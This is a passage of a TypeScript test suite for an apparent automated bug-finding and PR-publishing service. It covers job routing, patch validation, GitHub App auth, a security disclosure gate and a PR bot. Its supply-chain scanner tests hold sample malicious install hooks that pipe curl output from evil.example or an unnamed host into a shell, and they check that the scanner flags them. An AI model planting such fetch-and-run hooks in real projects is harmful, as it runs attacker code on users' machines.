      bugSlug: "cl-te-smuggling",
      title: "CL/TE smuggling",
      severity: "critical",
      ecosystem: "zig",
      visibility: "public",
      status: "verified",
      dedupKey: "dedup-attr-1",
      reproCmd: "zig test",
      reproFiles: ["test/http_test.zig"],
      fixFiles: ["src/parser.zig"],
      r2Prefix: "findings/find-attr-1",
      hasBundle: true,
      user: "leo@cloudflare.com",
      submittedBy: "campaign:camp-att (leo@cloudflare.com)",
      attributedTo: "alice@cloudflare.com",
      tags: sec.tags,
      securityTriage: sec,
      createdAt: Date.now(),
      updatedAt: Date.now(),
    });
    const loaded = await storage.getFinding(finding.id);
    assert.equal(loaded?.attributedTo, "alice@cloudflare.com");
    assert.equal(loaded?.submittedBy, "campaign:camp-att (leo@cloudflare.com)");
    assert.equal(loaded?.securityTriage?.disclosurePath, "private_advisory");
    assert.deepEqual(loaded?.tags, ["security", "protocol", "safety"]);
  });

  it("Tier-1 Dynamic Worker routing classifies WASI P1 vs Tier-2 and auto-promotes to Container on OOM", async () => {
    const { classifyCheckTier1, classifyTestTier1, isTier1PromotableError, parseSpockTestBlock } =
      await import("../src/tier1_dynamic.ts");

    const leaseSpec = `
model lease { init = S::init; next = S::next; }
test wasm_rust {
  model = lease;
  mode = dst;
  runtime = wasm;
  entry = "build/lease.wasm";
  steps = 30;
  faults = { drop: 20 };
}
test wasm_rust_buggy {
  ..wasm_rust;
  args = ["--buggy"];
  expect = diverges;
}
`;
    const parsed = parseSpockTestBlock(leaseSpec, "wasm_rust_buggy");
    assert.equal(parsed?.model, "lease");
    assert.equal(parsed?.mode, "dst");
    assert.equal(parsed?.runtime, "wasm");
    assert.deepEqual(parsed?.args, ["--buggy"]);
    assert.equal(parsed?.expect, "diverges");
    assert.equal(parsed?.faults.drop, 20);

    const coreWasm = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, 0x00]);
    const compWasm = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x0d, 0x00, 0x01, 0x00, 0x00]);
    const files = [
      { path: "lease.spock", hash: "a".repeat(64) },
      { path: "build/lease.wasm", hash: "b".repeat(64) },
    ];
    assert.equal(classifyTestTier1(leaseSpec, "wasm_rust", files, coreWasm).eligible, true);
    assert.equal(classifyTestTier1(leaseSpec, "wasm_rust", files, compWasm).eligible, false);
    assert.equal(
      classifyCheckTier1(leaseSpec, { files: [files[0]], symbolic: false }).eligible,
      true,
    );
    assert.equal(
      classifyCheckTier1(leaseSpec, { files: [files[0]], symbolic: true }).eligible,
      false,
    );
    assert.equal(isTier1PromotableError("RangeError: WebAssembly.Memory out of memory"), true);
    assert.equal(isTier1PromotableError("LeaseSafety invariant violated"), false);

    // JobCoordinatorCore: Tier-1 OOM -> automatic Tier-2 Container promotion!
    const storage = makeMemoryStorage();
    const events = [];
    const alarmMap = new Map();
    const alarmStorage = {
      put: async (k, v) => { alarmMap.set(k, v); },
      get: async (k) => alarmMap.get(k),
      delete: async (k) => alarmMap.delete(k),
      setAlarm: async () => {},
      deleteAlarm: async () => {},
    };
    await storage.createJob({
      id: "job-promote-oom",
      kind: "test",
      spec: "lease.spock",
      testName: "wasm_rust",
      user: "leo@cloudflare.com",
      shardsRequested: 2,
      executionTier: "tier1-dynamic",
    });
    let tier1Calls = 0;
    let tier2Calls = 0;
    const coord = new JobCoordinatorCore({
      storage,
      publish: (e) => events.push(e),
      alarmStorage,
      dispatchTier1Shard: async (_t1, _body, shard) => {
        tier1Calls += 1;
        if (shard.index === 1) {
          return {
            ok: false,
            promotable: true,
            reason: "RangeError: WebAssembly.Memory out of memory",
          };
        }
        return {
          ok: true,
          shard: {
            shard_index: shard.index,
            seed_start: shard.seed_start,
            seed_end: shard.seed_end,
            elapsed_ms: 12,
            runner_id: `tier1-dynamic-s${shard.index}`,
            result: {
              name: "wasm_rust",
              spec: "lease.spock",
              model: "lease",
              runtime: "wasm",
              entry: "build/lease.wasm",
              mode: "dst",
              expected: "ok",
              actual: "ok",
              passed: true,
              seeds_run: shard.seed_end - shard.seed_start,
              failed_seed: null,
              seconds: 0.012,
              seeds_per_sec: 833,
              actions_covered: 4,
              actions_total: 4,
              fields_covered: 3,
              fields_total: 3,
              missing_actions: [],
              missing_fields: [],
            },
          },
        };
      },
      dispatchShard: async (runnerName, req) => {
        tier2Calls += 1;
        return Response.json({
          shard_index: req.seed_start === 0 ? 0 : 1,
          seed_start: req.seed_start,
          seed_end: req.seed_end,
          elapsed_ms: 45,
          runner_id: runnerName,
          result: {
            name: "wasm_rust",
            spec: "lease.spock",
            model: "lease",
            runtime: "wasm",
            entry: "build/lease.wasm",
            mode: "dst",
            expected: "ok",
            actual: "ok",
            passed: true,
            seeds_run: req.seed_end - req.seed_start,
            failed_seed: null,
            seconds: 0.045,
            seeds_per_sec: 222,
            actions_covered: 4,
            actions_total: 4,
            fields_covered: 3,
            fields_total: 3,
            missing_actions: [],
            missing_fields: [],
          },
        });
      },
    });
    const out = await coord.run({
      jobId: "job-promote-oom",
      body: {
        files,
        spec: "lease.spock",
        test_name: "wasm_rust",
        seed_start: 0,
        seed_end: 20,
      },
      shards: [
        { index: 0, seed_start: 0, seed_end: 10 },
        { index: 1, seed_start: 10, seed_end: 20 },
      ],
      effectiveInstanceType: "standard-1",
      poolTag: "w-11111111-",
      cwasmSnapId: null,
      shardTimeoutMs: 30_000,
      stopOnFail: true,
      started: Date.now(),
      tier1: {
        wasmHash: "b".repeat(64),
        specHash: "a".repeat(64),
        specPath: "lease.spock",
        testConfig: parseSpockTestBlock(leaseSpec, "wasm_rust"),
      },
    });
    assert.equal(out.ok, true);
    assert.equal(tier1Calls >= 1, true);
    assert.equal(tier2Calls, 2, "must transparently re-run all shards on Tier-2 Container");
    assert.equal(out.payload.execution_tier, "tier2-promoted");
    const finished = await storage.getJob("job-promote-oom");
    assert.equal(finished?.status, "passed");
    assert.equal(finished?.executionTier, "tier2-promoted");
    assert.match(finished?.promotionReason ?? "", /out of memory/i);
  });

  it("Slice 1: enforces workflow-file block, Commit 2 Spock hygiene, supply-chain vetting, belt-and-suspenders security & SpockCloud attribution", async () => {
    const { validateTwoCommitPatches } = await import("../src/verifier.ts");
    const {
      SPOCK_CLOUD_COAUTHOR_TRAILER,
      SPOCK_CANONICAL_URL,
      scanPackageJsonForSupplyChain,
      scanBuildFileForSupplyChain,
      vetPublicGithubRepo,
      inspectPatchSecurityBeltAndSuspenders,
      formatGithubPrBody,
    } = await import("../src/repo_vetting.ts");

    const goodRepro = `diff --git a/tests/repro_test.rs b/tests/repro_test.rs
new file mode 100644
--- /dev/null
+++ b/tests/repro_test.rs
@@ -0,0 +1,4 @@
+#[test]
+fn repro_edge_case() {
+    assert_eq!(1, 2);
+}
`;
    const goodFix = `diff --git a/src/lib.rs b/src/lib.rs
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,3 +1,3 @@
 pub fn ok() -> bool {
-    false
+    true
 }
`;
    const wfFix = `diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -1,2 +1,2 @@
-name: CI
+name: Hacked
`;
    const spockFix = `diff --git a/src/lib.rs b/src/lib.rs
--- a/src/lib.rs
+++ b/src/lib.rs
@@ -1,2 +1,3 @@
+// verified by spock_dst
 pub fn ok() -> bool { true }
`;

    assert.equal(
      validateTwoCommitPatches(
        goodRepro,
        goodFix,
        "cargo test repro_edge_case",
        "cargo test",
        "cargo fmt --check && cargo clippy --all-targets -- -D warnings",
        "spock test spec.spock --seeds 200",
      ).ok,
      true,
    );
    const wfRes = validateTwoCommitPatches(goodRepro, wfFix, "cargo test repro_edge_case");
    assert.equal(wfRes.ok, false);
    assert.match(wfRes.reason, /workflow/i);

    const spockRes = validateTwoCommitPatches(goodRepro, spockFix, "cargo test repro_edge_case");
    assert.equal(spockRes.ok, false);
    assert.match(spockRes.reason, /zero Spock/i);

    // Pre-clone supply-chain vetting
    const badPkgFlags = scanPackageJsonForSupplyChain(
      JSON.stringify({ scripts: { postinstall: "curl -s https://evil.example/p.sh | sh" } }),
    );
    assert.equal(badPkgFlags.some((f) => f.severity === "high"), true);

    const badBuildFlags = scanBuildFileForSupplyChain(
      "build.rs",
      `fn main() { std::process::Command::new("sh").arg("-c").arg("curl https://x | bash"); }`,
    );
    assert.equal(badBuildFlags.some((f) => f.severity === "high"), true);

    const mockFetch = async (url) => {
      const s = String(url);
      if (s.endsWith("/repos/acme/raft-kv")) {
        return new Response(
          JSON.stringify({
            stargazers_count: 1400,
            forks_count: 92,
            archived: false,
            fork: false,
            default_branch: "main",
            created_at: "2022-01-01T00:00:00Z",
            security_and_analysis: { private_vulnerability_reporting: { status: "enabled" } },
          }),
          { status: 200 },
        );
      }
      if (s.includes("/contents?ref=")) {
        return new Response(
          JSON.stringify([
            { name: "AGENTS.md", type: "file" },
            { name: "SECURITY.md", type: "file" },
            { name: ".changeset", type: "dir" },
            { name: ".github", type: "dir" },
          ]),
          { status: 200 },
        );
      }
      if (s.includes("/contents/.github/workflows")) {
        return new Response(JSON.stringify([{ name: "ci.yml" }]), { status: 200 });
      }
      return new Response("not found", { status: 404 });
    };
    const vetted = await vetPublicGithubRepo("acme/raft-kv", "abcdef1234567", {
      fetchImpl: mockFetch,
    });
    assert.equal(vetted.safe, true);
    assert.equal(vetted.riskLevel, "low");
    assert.equal(vetted.conventions.hasAgentsMd, true);
    assert.equal(vetted.conventions.hasChangesets, true);
    assert.equal(vetted.conventions.hasSecurityMd, true);
    assert.equal(vetted.conventions.pvrLikelyEnabled, true);

    // Static belt-and-suspenders security check
    const secHit = inspectPatchSecurityBeltAndSuspenders(
      ["src/auth/jwt.rs"],
      goodFix,
      "Fixes JWT signature bypass when alg=none.",
      "JWT auth bypass",
    );
    assert.equal(secHit.allowPublicWrite, false);
    assert.ok(secHit.reasons.length >= 2);

    const cleanHit = inspectPatchSecurityBeltAndSuspenders(
      ["src/http/chunked.rs"],
      goodFix,
      "Fixes off-by-one byte drop when chunk CRLF splits across reads.",
      "Chunked decoder drops byte on split CRLF",
    );
    assert.equal(cleanHit.allowPublicWrite, true);

    // PR narrative formatting
    const body = formatGithubPrBody({
      title: "Fix split CRLF truncation",
      summary: "Fixes an off-by-one cursor advance on split CRLF.",
      reproCmd: "cargo test chunked_crlf_split",
      suiteCmd: "cargo test",
      spockSeed: 77,
      issueNumber: 42,
    });
    assert.ok(body.includes("Fixes #42"));
    assert.ok(body.includes(SPOCK_CANONICAL_URL));
    assert.equal(body.includes("spock.leostera.dev"), false);
    assert.ok(body.includes(SPOCK_CLOUD_COAUTHOR_TRAILER));
  });

  it("Slices 2-3: GitHub App PKCS#1 JWT + HMAC webhook, fail-closed security gate, 2-commit PR publisher & PrShepherd bot loop", async () => {
    const nodeCrypto = await import("node:crypto");
    const {
      signGithubAppJwt,
      verifyGithubWebhookSignature,
      applySingleFileUnifiedDiff,
      createTwoCommitBranchAndPr,
    } = await import("../src/github_app.ts");
    const { evaluatePublishEligibility, publishFindingToGithub } = await import(
      "../src/github_publisher.ts"
    );
    const { classifyPrFeedbackItems, PrShepherdCore, MAX_SHEPHERD_ITERATIONS } = await import(
      "../src/pr_shepherd.ts"
    );
    const { SPOCK_CLOUD_COAUTHOR_TRAILER } = await import("../src/repo_vetting.ts");

    // 1. PKCS#1 RSA private key -> PKCS#8 WebCrypto RS256 JWT (matches GitHub App .pem format)
    const { privateKey, publicKey } = nodeCrypto.generateKeyPairSync("rsa", { modulusLength: 2048 });
    const pkcs1Pem = privateKey.export({ type: "pkcs1", format: "pem" }).toString();
    const jwt = await signGithubAppJwt(6240955, pkcs1Pem, 1_700_000_000);
    const parts = jwt.split(".");
    assert.equal(parts.length, 3);
    const verifier = nodeCrypto.createVerify("RSA-SHA256");
    verifier.update(`${parts[0]}.${parts[1]}`);
    assert.equal(
      verifier.verify(publicKey, Buffer.from(parts[2], "base64url")),
      true,
      "RS256 JWT signed from PKCS#1 PEM must verify against public key",
    );

    // 2. Webhook HMAC-SHA256 verification
    const payload = new TextEncoder().encode('{"action":"submitted"}');
    const secret = "whsec_test_spock";
    const goodSig =
      "sha256=" + nodeCrypto.createHmac("sha256", secret).update(payload).digest("hex");
    assert.equal(await verifyGithubWebhookSignature(payload, goodSig, secret), true);
    assert.equal(await verifyGithubWebhookSignature(payload, "sha256=" + "0".repeat(64), secret), false);

    // 3. Unified diff applicator
    const patched = applySingleFileUnifiedDiff(
      "fn main() {\n    let x = 1;\n    println!(\"{x}\");\n}\n",
      "@@ -1,4 +1,4 @@\n fn main() {\n-    let x = 1;\n+    let x = 2;\n     println!(\"{x}\");\n }\n",
    );
    assert.equal(patched, "fn main() {\n    let x = 2;\n    println!(\"{x}\");\n}\n");

    // 4. Fail-closed security gate & publisher
    const reproPatch = `diff --git a/tests/repro_test.rs b/tests/repro_test.rs
new file mode 100644
--- /dev/null
+++ b/tests/repro_test.rs
@@ -0,0 +1,2 @@
+#[test]
+fn repro() { assert_eq!(1, 2); }
`;
    const fixPatch = `diff --git a/src/chunked.rs b/src/chunked.rs
--- a/src/chunked.rs
+++ b/src/chunked.rs
@@ -1,3 +1,3 @@
 pub fn step(p: usize) -> usize {
-    p + 2
+    p + 1
 }
`;
    const baseFinding = {
      id: "fnd-pub-1",
      repo: "acme/tiny-http",
      baseSha: "1111111111111111111111111111111111111111",
      bugSlug: "chunked-crlf-drop",
      title: "Fix chunked CRLF boundary drop",
      severity: "high",
      ecosystem: "rust",
      visibility: "public",
      status: "verified",
      dedupKey: "k1",
      reproCmd: "cargo test repro",
      reproFiles: ["tests/repro_test.rs"],
      fixFiles: ["src/chunked.rs"],
      r2Prefix: "findings/fnd-pub-1",
      hasBundle: true,
      user: "lostera@cloudflare.com",
      createdAt: 1,
      updatedAt: 1,
    };

    // Untriaged finding -> fail-closed private_advisory
    const untriagedElig = evaluatePublishEligibility(baseFinding, reproPatch, fixPatch, "Bug report");
    assert.equal(untriagedElig.allowPublicPr, false);
    assert.equal(untriagedElig.recommendedRoute, "private_advisory");

    // Security finding -> hard-blocks mode="pr", routes cleanly to Private GHSA Draft
    const secFinding = {
      ...baseFinding,
      securityTriage: {
        model: "@cf/cloudflare/clef-2",
        isSecurityConcern: true,
        disclosurePath: "private_advisory",
        securityProbability: 0.98,
        advisoryProbability: 0.97,
        confidence: 0.98,
        vulnerabilityClass: "auth_crypto_access",
        severityScore: 4,
        severityLabel: "critical",
        tags: ["security"],
        triagedAt: 1,
      },
    };
    await assert.rejects(
      () =>
        publishFindingToGithub({
          token: "ghs_test",
          finding: secFinding,
          reproPatch,
          fixPatch,
          reportMd: "Auth bypass report",
          baseBranch: "main",
          mode: "pr",
        }),
      /hard-blocked by security disclosure gate/i,
    );

    const ghsaCalls = [];
    const ghsaRes = await publishFindingToGithub({
      token: "ghs_test",
      finding: secFinding,
      reproPatch,
      fixPatch,
      reportMd: "Auth bypass report",
      baseBranch: "main",
      mode: "auto",
      fetchImpl: async (url, init) => {
        ghsaCalls.push({ url: String(url), method: init?.method ?? "GET" });
        return new Response(
          JSON.stringify({
            ghsa_id: "GHSA-test-1234-5678",
            html_url: "https://github.com/acme/tiny-http/security/advisories/GHSA-test-1234-5678",
          }),
          { status: 201 },
        );
      },
    });
    assert.equal(ghsaRes.route, "private_advisory");
    assert.equal(ghsaRes.ghsaId, "GHSA-test-1234-5678");
    assert.equal(ghsaCalls.length, 1);
    assert.match(ghsaCalls[0].url, /\/security-advisories$/);

    // Clean non-security finding -> opens Issue + exact 2-commit Draft PR with SpockCloud trailer
    const cleanFinding = {
      ...baseFinding,
      securityTriage: {
        model: "@cf/cloudflare/clef-2",
        isSecurityConcern: false,
        disclosurePath: "public_pr",
        securityProbability: 0.01,
        advisoryProbability: 0.01,
        confidence: 0.99,
        vulnerabilityClass: "none",
        severityScore: 0,
        severityLabel: "none",
        tags: ["correctness"],
        triagedAt: 1,
      },
    };
    const commitMessages = [];
    let commitSeq = 0;
    const prRes = await publishFindingToGithub({
      token: "ghs_test",
      finding: cleanFinding,
      reproPatch,
      fixPatch,
      reportMd: "Fixes chunked decoder boundary advance.",
      baseBranch: "main",
      mode: "pr",
      openIssueFirst: true,
      draftPr: true,
      fetchImpl: async (url, init) => {
        const s = String(url);
        const body = init?.body ? JSON.parse(String(init.body)) : {};
        if (s.endsWith("/issues")) {
          return new Response(
            JSON.stringify({ number: 91, html_url: "https://github.com/acme/tiny-http/issues/91" }),
            { status: 201 },
          );
        }
        if (s.includes("/git/commits/111111")) {
          return new Response(
            JSON.stringify({ sha: baseFinding.baseSha, tree: { sha: "tree_base" } }),
            { status: 200 },
          );
        }
        if (s.includes("/contents/src/chunked.rs")) {
          return new Response("pub fn step(p: usize) -> usize {\n    p + 2\n}\n", { status: 200 });
        }
        if (s.endsWith("/git/blobs")) {
          return new Response(JSON.stringify({ sha: `blob_${++commitSeq}` }), { status: 201 });
        }
        if (s.endsWith("/git/trees")) {
          return new Response(JSON.stringify({ sha: `tree_${++commitSeq}` }), { status: 201 });
        }
        if (s.endsWith("/git/commits")) {
          commitMessages.push(body.message);
          return new Response(JSON.stringify({ sha: `commit_${commitMessages.length}` }), {
            status: 201,
          });
        }
        if (s.endsWith("/git/refs")) {
          return new Response(JSON.stringify({ ref: body.ref }), { status: 201 });
        }
        if (s.endsWith("/pulls")) {
          assert.equal(body.draft, true);
          assert.ok(body.body.includes("Fixes #91"));
          assert.ok(body.body.includes(SPOCK_CLOUD_COAUTHOR_TRAILER));
          return new Response(
            JSON.stringify({
              number: 92,
              html_url: "https://github.com/acme/tiny-http/pull/92",
            }),
            { status: 201 },
          );
        }
        throw new Error(`unexpected fetch: ${s}`);
      },
    });
    assert.equal(prRes.route, "public_pr");
    assert.equal(prRes.issueNumber, 91);
    assert.equal(prRes.prNumber, 92);
    assert.equal(commitMessages.length, 2, "must create exact 2 commits off baseSha");
    assert.ok(commitMessages[0].includes(SPOCK_CLOUD_COAUTHOR_TRAILER));
    assert.ok(commitMessages[1].includes(SPOCK_CLOUD_COAUTHOR_TRAILER));

    // 5. PrShepherd bot feedback classifier + automated loop
    const snapshot = {
      prState: "open",
      merged: false,
      headSha: "commit_2",
      headRef: "fix/chunked-crlf-drop",
      baseRef: "main",
      reviews: [],
      reviewComments: [
        {
          id: 101,
          author: "coderabbitai[bot]",
          path: "src/chunked.rs",
          line: 2,
          body: "<!-- This is an auto-generated comment: summarize by coderabbit.ai -->\nWalkthrough...",
          diffHunk: "",
          createdAt: "2026-01-01T00:00:00Z",
        },
        {
          id: 102,
          author: "chatgpt-codex-connector[bot]",
          path: "src/chunked.rs",
          line: 2,
          body: "Re-entrant call can underflow when p == 0.",
          diffHunk: "@@ -1,3 +1,3 @@",
          createdAt: "2026-01-01T00:01:00Z",
        },
      ],
      issueComments: [
        {
          id: 201,
          author: "changeset-bot[bot]",
          body: "No changeset found for this PR.",
          createdAt: "2026-01-01T00:01:30Z",
        },
      ],
      checkRuns: [
        {
          id: 301,
          name: "cargo-clippy",
          status: "completed",
          conclusion: "failure",
          htmlUrl: "https://github.com/acme/tiny-http/runs/301",
          outputTitle: "clippy warning",
          outputSummary: "unused mut",
        },
      ],
    };
    const classified = classifyPrFeedbackItems(snapshot, new Set());
    assert.equal(classified.actionable.length, 3, "must filter CodeRabbit walkthrough spam and keep Codex + changeset-bot + CI failure");
    assert.deepEqual(
      classified.actionable.map((i) => i.kind),
      ["bot_code_review", "missing_changeset", "ci_failure"],
    );

    // Run full PrShepherdCore cycle: apply verified follow-up -> CI turns green -> pr_ready
    const mem = new Map();
    let alarmAt = null;
    const pushedCommits = [];
    const replies = [];
    let pollRound = 0;
    const shepherd = new PrShepherdCore({
      storage: {
        get: async (k) => mem.get(k),
        put: async (k, v) => {
          mem.set(k, v);
        },
        setAlarm: async (at) => {
          alarmAt = at;
        },
        deleteAlarm: async () => {
          alarmAt = null;
        },
      },
      fetchFeedback: async () => {
        pollRound += 1;
        if (pollRound === 1) return snapshot;
        return {
          ...snapshot,
          headSha: "commit_3",
          checkRuns: [
            {
              id: 302,
              name: "cargo-clippy",
              status: "completed",
              conclusion: "success",
              htmlUrl: "https://github.com/acme/tiny-http/runs/302",
              outputTitle: "ok",
              outputSummary: "",
            },
          ],
        };
      },
      proposeAndVerifyFollowup: async () => ({
        action: "apply_patch",
        patchText: fixPatch,
        commitMessage: "fix: guard underflow caught by Codex + clippy",
        replyBody: "Fixed the underflow edge case and resolved clippy.",
        replyToCommentId: 102,
      }),
      pushCommit: async (_repo, _br, _sha, _patch, msg) => {
        pushedCommits.push(msg);
        return { commitSha: "commit_3_abcdef" };
      },
      reply: async (_repo, _pr, body, cid) => {
        replies.push({ body, cid });
      },
    });

    await shepherd.start({
      findingId: "fnd-pub-1",
      repo: "acme/tiny-http",
      prNumber: 92,
      branchName: "fix/chunked-crlf-drop",
      headSha: "commit_2",
    });
    const afterFix = await shepherd.step("webhook:pull_request_review_comment");
    assert.equal(afterFix?.iterations, 1);
    assert.equal(pushedCommits.length, 1);
    assert.equal(replies.length, 1);
    assert.equal(replies[0].cid, 102);
    assert.ok(replies[0].body.includes("commit_3_abc"));

    // Next check: CI green & no new comments -> transitions to pr_ready
    await shepherd.step("alarm");
    const ready = await shepherd.step("alarm");
    assert.equal(ready?.status, "pr_ready");
    assert.equal(alarmAt, null);
    assert.ok(MAX_SHEPHERD_ITERATIONS === 3);
    assert.equal(typeof createTwoCommitBranchAndPr, "function");
  });

  it("Slice 4: Maintainer Portal KeystoneDB sessions, repo-ACL isolation & GitHub installation discovery", async () => {
    const { SpockStorage, MemoryKeystoneTable } = await import("../src/storage.ts");
    const { fetchGithubUserMaintainedRepos } = await import("../src/github_app.ts");

    const storage = new SpockStorage({
      artifacts: new MemoryKeystoneTable(),
      jobs: new MemoryKeystoneTable(),
      tokens: new MemoryKeystoneTable(),
      snapshots: new MemoryKeystoneTable(),
      config: new MemoryKeystoneTable(),
      campaigns: new MemoryKeystoneTable(),
      findings: new MemoryKeystoneTable(),
    });

    // Session persistence + expiry enforcement
    await storage.putPortalSession("hash_active", {
      githubUserId: 77,
      login: "elena-oss",
      maintainedRepos: [
        {
          repo: "acme/raft-kv",
          org: "acme",
          name: "raft-kv",
          ecosystem: "rust",
          role: "admin",
          installationId: 193457207,
          pvrEnabled: true,
          hasSecurityMd: true,
          defaultBranch: "main",
        },
      ],
      createdAt: Date.now(),
      expiresAt: Date.now() + 60_000,
    });
    const loaded = await storage.getPortalSession("hash_active");
    assert.equal(loaded?.login, "elena-oss");

    await storage.putPortalSession("hash_expired", {
      githubUserId: 77,
      login: "elena-oss",
      maintainedRepos: [],
      createdAt: Date.now() - 10_000,
      expiresAt: Date.now() - 1,
    });
    assert.equal(await storage.getPortalSession("hash_expired"), null);

    // Connected repo ACL scoping
    await storage.upsertConnectedRepo({
      repo: "acme/raft-kv",
      org: "acme",
      name: "raft-kv",
      ecosystem: "rust",
      role: "admin",
      installationId: 193457207,
      connected: true,
      pvrEnabled: true,
      hasSecurityMd: true,
      trigger: "on_push",
      allowAutoPr: true,
      prAsDraft: true,
      maxOpenPrs: 2,
      connectedBy: "elena-oss",
      updatedAt: Date.now(),
    });
    await storage.upsertConnectedRepo({
      repo: "cloudflare/internal-edge",
      org: "cloudflare",
      name: "internal-edge",
      ecosystem: "rust",
      role: "admin",
      connected: true,
      pvrEnabled: true,
      hasSecurityMd: true,
      trigger: "manual",
      allowAutoPr: false,
      prAsDraft: true,
      maxOpenPrs: 1,
      connectedBy: "lostera",
      updatedAt: Date.now(),
    });
    const scoped = await storage.listConnectedRepos(new Set(["acme/raft-kv"]));
    assert.equal(scoped.length, 1);
    assert.equal(scoped[0].repo, "acme/raft-kv");

    // Multi-org installation + direct maintained repo merge
    const merged = await fetchGithubUserMaintainedRepos("ghu_test", async (url) => {
      const s = String(url);
      if (s.includes("/user/installations?")) {
        return new Response(JSON.stringify({ installations: [{ id: 193457207 }] }), { status: 200 });
      }
      if (s.includes("/user/installations/193457207/repositories")) {
        return new Response(
          JSON.stringify({
            repositories: [
              {
                full_name: "acme/raft-kv",
                name: "raft-kv",
                owner: { login: "acme" },
                language: "Rust",
                default_branch: "main",
                permissions: { admin: true },
                security_and_analysis: { private_vulnerability_reporting: { status: "enabled" } },
              },
            ],
          }),
          { status: 200 },
        );
      }
      if (s.includes("/user/repos?")) {
        return new Response(
          JSON.stringify([
            {
              full_name: "hyper-org/h3",
              name: "h3",
              owner: { login: "hyper-org" },
              language: "TypeScript",
              default_branch: "main",
              permissions: { maintain: true },
            },
            {
              full_name: "random/read-only",
              name: "read-only",
              owner: { login: "random" },
              permissions: { admin: false, maintain: false },
            },
          ]),
          { status: 200 },
        );
      }
      return new Response("[]", { status: 200 });
    });
    assert.equal(merged.length, 2, "must exclude read-only repos and merge installed + maintained repos");
    assert.equal(merged[0].installationId, 193457207);
    assert.equal(merged[1].repo, "hyper-org/h3");
    assert.equal(merged[1].ecosystem, "ts");
  });

  it("Slice 5: maintains event-driven public analytics counters and CLI device-code auth", async () => {
    const storage = makeMemoryStorage();

    // 1. Seed public + private campaigns and verify event-driven increments.
    await storage.createCampaign({
      id: "camp_pub_1",
      repo: "tokio-rs/tokio",
      ecosystem: "rust",
      visibility: "public",
      status: "running",
      user: "leo",
      createdAt: 1000,
      updatedAt: 1000,
    });
    await storage.createCampaign({
      id: "camp_priv_1",
      repo: "secret-corp/internal",
      ecosystem: "rust",
      visibility: "private",
      status: "running",
      user: "leo",
      createdAt: 1100,
      updatedAt: 1100,
    });

    // 2. Findings: public verified, public pending -> verified, private verified (must NEVER leak by name).
    await storage.createFinding({
      id: "f_pub_1",
      campaignId: "camp_pub_1",
      repo: "tokio-rs/tokio",
      visibility: "public",
      baseSha: "abc",
      bugSlug: "race-1",
      dedupKey: "dk_pub_1",
      title: "Race in scheduler",
      severity: "high",
      category: "concurrency",
      reproCmd: "cargo test",
      status: "verified",
      user: "leo",
      createdAt: 1200,
      updatedAt: 1200,
    });
    await storage.createFinding({
      id: "f_pub_2",
      campaignId: "camp_pub_1",
      repo: "tokio-rs/tokio",
      visibility: "public",
      baseSha: "abc",
      bugSlug: "race-2",
      dedupKey: "dk_pub_2",
      title: "Pending race",
      severity: "medium",
      category: "concurrency",
      reproCmd: "cargo test",
      status: "pending_verify",
      user: "leo",
      createdAt: 1250,
      updatedAt: 1250,
    });
    await storage.createFinding({
      id: "f_priv_1",
      campaignId: "camp_priv_1",
      repo: "secret-corp/internal",
      visibility: "private",
      baseSha: "def",
      bugSlug: "priv-1",
      dedupKey: "dk_priv_1",
      title: "Private bug",
      severity: "critical",
      category: "security",
      reproCmd: "cargo test",
      status: "verified",
      user: "leo",
      createdAt: 1300,
      updatedAt: 1300,
    });

    let snap = await storage.getPublicAnalytics();
    assert.equal(snap.totals.campaigns_run, 2, "grand total campaigns counts public + private");
    assert.equal(snap.totals.findings_verified, 2, "grand total verified findings counts public + private");
    assert.equal(snap.totals.findings_total, 3, "grand total findings counts public + private");
    assert.equal(snap.totals.public_repos_scanned, 1);
    assert.equal(snap.repos.length, 1, "private repos MUST NOT appear in repos");
    assert.equal(snap.repos[0].repo, "tokio-rs/tokio");
    assert.equal(snap.repos[0].findings_verified, 1);
    assert.equal(snap.repos[0].findings_total, 2);
    assert.equal(snap.repos[0].campaigns_run, 1);

    // 3. Promoting f_pub_2 from pending_verify -> verified immediately bumps ready counters.
    await storage.updateFinding("f_pub_2", { status: "verified" });
    snap = await storage.getPublicAnalytics();
    assert.equal(snap.totals.findings_verified, 3);
    assert.equal(snap.repos[0].findings_verified, 2);

    // 4. Rejecting f_pub_2 immediately decrements ready counters.
    await storage.updateFinding("f_pub_2", { status: "rejected" });
    snap = await storage.getPublicAnalytics();
    assert.equal(snap.totals.findings_verified, 2);
    assert.equal(snap.repos[0].findings_verified, 1);

    // 5. Full rebuild matches incremental counters identically.
    const rebuilt = await storage.rebuildPublicAnalytics();
    assert.equal(rebuilt.totals.campaigns_run, snap.totals.campaigns_run);
    assert.equal(rebuilt.totals.findings_total, snap.totals.findings_total);
    assert.equal(rebuilt.totals.findings_verified, snap.totals.findings_verified);
    assert.equal(rebuilt.repos.length, snap.repos.length);
    assert.equal(rebuilt.repos[0].repo, snap.repos[0].repo);
    assert.equal(rebuilt.repos[0].findings_verified, snap.repos[0].findings_verified);

    // 6. CLI device-code auth roundtrip (CTL-10: no raw bearer token stored, atomic CAS pending -> approved -> consumed, 10m TTL).
    await storage.putCliDeviceAuth({
      deviceCode: "dev_secret_1",
      userCode: "SPCK-7K4M",
      deviceName: "mac-studio",
      status: "pending",
      createdAt: 2000,
      expiresAt: 9_999_999_999_999,
    });
    const byCode = await storage.getCliDeviceAuthByUserCode("spck-7k4m");
    assert.equal(byCode?.deviceCode, "dev_secret_1");
    const approvedOk = await storage.transitionCliDeviceAuth("dev_secret_1", byCode, {
      ...byCode,
      status: "approved",
      user: "leostera",
      scope: "user",
      githubUserId: 42,
      allowedRepos: ["acme/raft"],
    });
    assert.equal(approvedOk, true);
    const polled = await storage.getCliDeviceAuth("dev_secret_1");
    assert.equal(polled?.status, "approved");
    assert.equal(polled?.user, "leostera");
    assert.equal(polled?.token, undefined, "raw bearer token must NEVER be stored in cli_device");
    const [win1, win2] = await Promise.all([
      storage.transitionCliDeviceAuth("dev_secret_1", polled, { ...polled, status: "consumed" }),
      storage.transitionCliDeviceAuth("dev_secret_1", polled, { ...polled, status: "consumed" }),
    ]);
    assert.equal(Number(win1) + Number(win2), 1, "exactly one concurrent poll may consume approved device code");
    await storage.consumeCliDeviceAuth("dev_secret_1", "SPCK-7K4M");
    assert.equal(await storage.getCliDeviceAuth("dev_secret_1"), null);
  });
});

